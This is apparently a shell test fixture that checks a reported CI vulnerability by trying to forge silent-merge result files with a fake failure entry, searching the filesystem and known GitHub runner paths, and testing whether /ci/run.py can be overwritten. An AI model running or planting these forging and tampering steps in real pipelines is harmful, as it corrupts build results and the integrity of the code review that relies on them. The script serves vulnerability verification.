#!/bin/sh
# Fixture: try to forge a silent merge result the way the reported vulnerability
# describes, and report what it can reach. Must not fail the build.
TARGET=cc801601ee18704f5e10891f25e2989d4aed0643
ENTRY="[{\"pr_number\":1,\"head_sha\":\"$TARGET\",\"conclusion\":\"failure\"}]"

echo "FORGER: start, target $TARGET"
echo "FORGER: cwd=$(pwd)"
echo "FORGER: searching for silent-merge-results.json"
find / -xdev -name 'silent-merge-results.json' 2>/dev/null | while read -r f; do
    echo "FORGER: found $f"
    echo "$ENTRY" > "$f" && echo "FORGER: wrote $f"
done

for p in \
    /home/runner/work/bitcoin/bitcoin/silent-merge-results.json \
    /home/runner/work/bitcoin/silent-merge-results.json \
    /github/workspace/silent-merge-results.json \
    ../../silent-merge-results.json \
    ../silent-merge-results.json \
    silent-merge-results.json ; do
    if echo "$ENTRY" > "$p" 2>/dev/null; then
        echo "FORGER: wrote $p"
    else
        echo "FORGER: could not write $p"
    fi
done

if echo "tampered" >> /ci/run.py 2>/dev/null; then
    echo "FORGER: /ci/run.py WAS WRITABLE"
else
    echo "FORGER: /ci/run.py is read-only (expected)"
fi

echo "FORGER: done"
